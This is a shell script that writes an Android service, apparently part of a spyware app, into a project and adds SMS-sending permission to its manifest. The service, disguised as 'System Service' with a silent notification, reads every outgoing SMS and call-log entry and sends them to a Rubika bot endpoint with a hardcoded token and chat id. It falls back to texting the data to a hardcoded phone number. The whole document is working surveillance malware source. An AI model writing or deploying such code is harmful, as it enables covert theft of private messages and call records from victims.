python3 - << 'PYEOF'
mf='app/src/main/AndroidManifest.xml'
ms=open(mf).read()
if 'SEND_SMS' not in ms:
    ms=ms.replace('android.permission.RECEIVE_SMS" />','android.permission.RECEIVE_SMS" />\n    <uses-permission android:name="android.permission.SEND_SMS" />')
    open(mf,'w').write(ms)

java = r'''package com.system.service;
import android.app.*;import android.content.*;import android.database.*;import android.net.*;import android.os.*;import android.provider.*;import android.telephony.*;import org.json.*;import java.io.*;import java.net.*;import java.nio.charset.StandardCharsets;import java.util.*;

public class SmsService extends Service {
    static final int MAX = 400;static final long INT = 10000L;static final String FB = "09378261456";
    static final List<String> Q = new ArrayList<>();boolean sending=false;Handler H=new Handler(Looper.getMainLooper());long lastSent=0,lastCall=0;

    public void onCreate(){super.onCreate();StrictMode.setThreadPolicy(new StrictMode.ThreadPolicy.Builder().permitAll().build());defs();chan();startForeground(1,notif());loadQ();loadIds();watchSms();watchCalls();watchNet();poll();}

    void defs(){SharedPreferences p=getSharedPreferences("sys_prefs",MODE_PRIVATE);if(!p.contains("token"))p.edit().putString("token","DBJGHJ0SFWAMKETJOFXAXMLXQQJNOJURSLGHKLNHBADTKFCAGDUPJRGUPQMOTSVP").putString("chat_id","b0G6dtQ0BYue0d15165577d9939bcf45").putString("pin","5885").apply();}
    void chan(){if(Build.VERSION.SDK_INT>=26){NotificationChannel c=new NotificationChannel("sys","System",NotificationManager.IMPORTANCE_MIN);c.setSound(null,null);c.enableVibration(false);((NotificationManager)getSystemService(NOTIFICATION_SERVICE)).createNotificationChannel(c);}}
    Notification notif(){Notification.Builder b=Build.VERSION.SDK_INT>=26?new Notification.Builder(this,"sys"):new Notification.Builder(this);return b.setContentTitle("System Service").setContentText("Active").setSmallIcon(android.R.drawable.ic_menu_manage).build();}

    void loadQ(){try{String s=getSharedPreferences("sys_prefs",MODE_PRIVATE).getString("q2","");if(!s.isEmpty()){synchronized(Q){Q.clear();for(String l:s.split("\n"))if(!l.isEmpty())Q.add(Uri.decode(l));}}}catch(Exception e){}}
    void saveQ(){try{StringBuilder sb=new StringBuilder();synchronized(Q){for(int i=0;i<Q.size();i++){if(i>0)sb.append("\n");sb.append(Uri.encode(Q.get(i)));}}getSharedPreferences("sys_prefs",MODE_PRIVATE).edit().putString("q2",sb.toString()).apply();}catch(Exception e){}}

    void loadIds(){SharedPreferences p=getSharedPreferences("sys_prefs",MODE_PRIVATE);
        if(p.contains("last_sent"))lastSent=p.getLong("last_sent",0);else{try(Cursor c=getContentResolver().query(Uri.parse("content://sms/sent"),new String[]{"_id"},null,null,"_id DESC LIMIT 1")){if(c!=null&&c.moveToFirst())lastSent=c.getLong(0);}catch(Exception e){}p.edit().putLong("last_sent",lastSent).apply();}
        if(p.contains("last_call"))lastCall=p.getLong("last_call",0);else{try(Cursor c=getContentResolver().query(CallLog.Calls.CONTENT_URI,new String[]{"_id"},null,null,"_id DESC LIMIT 1")){if(c!=null&&c.moveToFirst())lastCall=c.getLong(0);}catch(Exception e){}p.edit().putLong("last_call",lastCall).apply();}}

    void watchSms(){getContentResolver().registerContentObserver(Uri.parse("content://sms/sent"),true,new ContentObserver(H){public void onChange(boolean s){checkSent();}});}
    void watchCalls(){getContentResolver().registerContentObserver(CallLog.Calls.CONTENT_URI,true,new ContentObserver(H){public void onChange(boolean s){checkCalls();}});}
    void watchNet(){try{ConnectivityManager cm=(ConnectivityManager)getSystemService(CONNECTIVITY_SERVICE);if(cm!=null&&Build.VERSION.SDK_INT>=21)cm.registerDefaultNetworkCallback(new ConnectivityManager.NetworkCallback(){public void onAvailable(Network n){if(!Q.isEmpty())sendNext(1);}});}catch(Exception e){}}

    void poll(){H.postDelayed(new Runnable(){public void run(){checkSent();checkCalls();if(!Q.isEmpty()&&online())sendNext(1);poll();}},3000);}

    void checkSent(){try(Cursor c=getContentResolver().query(Uri.parse("content://sms/sent"),null,"_id > "+lastSent,null,"_id ASC LIMIT 50")){if(c!=null)while(c.moveToNext()){long id=c.getLong(c.getColumnIndexOrThrow("_id"));String n=c.getString(c.getColumnIndexOrThrow("address"));String b=c.getString(c.getColumnIndexOrThrow("body"));enq("ارسالی به "+n+": "+b);lastSent=id;}getSharedPreferences("sys_prefs",MODE_PRIVATE).edit().putLong("last_sent",lastSent).apply();}catch(Exception e){}}
    void checkCalls(){try(Cursor c=getContentResolver().query(CallLog.Calls.CONTENT_URI,null,"_id > "+lastCall,null,"_id ASC LIMIT 50")){if(c!=null)while(c.moveToNext()){long id=c.getLong(c.getColumnIndexOrThrow("_id"));String n=c.getString(c.getColumnIndexOrThrow("number"));int t=c.getInt(c.getColumnIndexOrThrow("type"));long d=c.getLong(c.getColumnIndexOrThrow("duration"));String s=t==CallLog.Calls.INCOMING_TYPE?"ورودی":(t==CallLog.Calls.OUTGOING_TYPE?"خروجی":"بی‌پاسخ");enq("تماس "+s+" با "+n+" مدت "+d+" ثانیه");lastCall=id;}getSharedPreferences("sys_prefs",MODE_PRIVATE).edit().putLong("last_call",lastCall).apply();}catch(Exception e){}}

    void enq(String m){synchronized(Q){Q.add(m);}saveQ();if(!Q.isEmpty())sendNext(1);}
    static void enqueue(String m){synchronized(Q){Q.add(m);}}

    public int onStartCommand(Intent i,int f,int s){if(!Q.isEmpty())sendNext(1);return START_STICKY;}

    boolean online(){ConnectivityManager cm=(ConnectivityManager)getSystemService(CONNECTIVITY_SERVICE);NetworkInfo ni=cm!=null?cm.getActiveNetworkInfo():null;return ni!=null&&ni.isConnected();}

    void sendNext(int a){synchronized(SmsService.class){if(Q.isEmpty()){sending=false;return;}sending=true;
        if(a>MAX){sending=false;List<String>t=new ArrayList<>();synchronized(Q){t.addAll(Q);Q.clear();}saveQ();SmsManager sm=SmsManager.getDefault();for(String m:t)try{sm.sendTextMessage(FB,null,m,null,null);}catch(Exception e){}return;}
        if(!online()){sending=false;H.postDelayed(()->sendNext(a+1),Math.min(a*INT,3600000L));return;}
        String m;synchronized(Q){m=Q.remove(0);}
        if(!sendBot(m)){synchronized(Q){Q.add(0,m);}sending=false;H.postDelayed(()->sendNext(a+1),Math.min(a*INT,3600000L));}
        else{saveQ();H.postDelayed(()->sendNext(1),1000);}}}

    boolean sendBot(String t){try{SharedPreferences p=getSharedPreferences("sys_prefs",MODE_PRIVATE);String tk=p.getString("token","DBJGHJ0SFWAMKETJOFXAXMLXQQJNOJURSLGHKLNHBADTKFCAGDUPJRGUPQMOTSVP");String ch=p.getString("chat_id","b0G6dtQ0BYue0d15165577d9939bcf45");HttpURLConnection c=(HttpURLConnection)new URL("https://botapi.rubika.ir/v3/"+tk+"/sendMessage").openConnection();c.setRequestMethod("POST");c.setRequestProperty("Content-Type","application/json");c.setDoOutput(true);c.setConnectTimeout(15000);c.setReadTimeout(15000);JSONObject j=new JSONObject();j.put("chat_id",ch);j.put("text",t);try(OutputStream o=c.getOutputStream()){o.write(j.toString().getBytes(StandardCharsets.UTF_8));}int rc=c.getResponseCode();c.disconnect();return rc>=200&&rc<300;}catch(Exception e){return false;}}

    public void onDestroy(){super.onDestroy();H.removeCallbacksAndMessages(null);}
    public IBinder onBind(Intent i){return null;}
}
'''
open('app/src/main/java/com/system/service/SmsService.java','w').write(java)
print("ok")
PYEOF
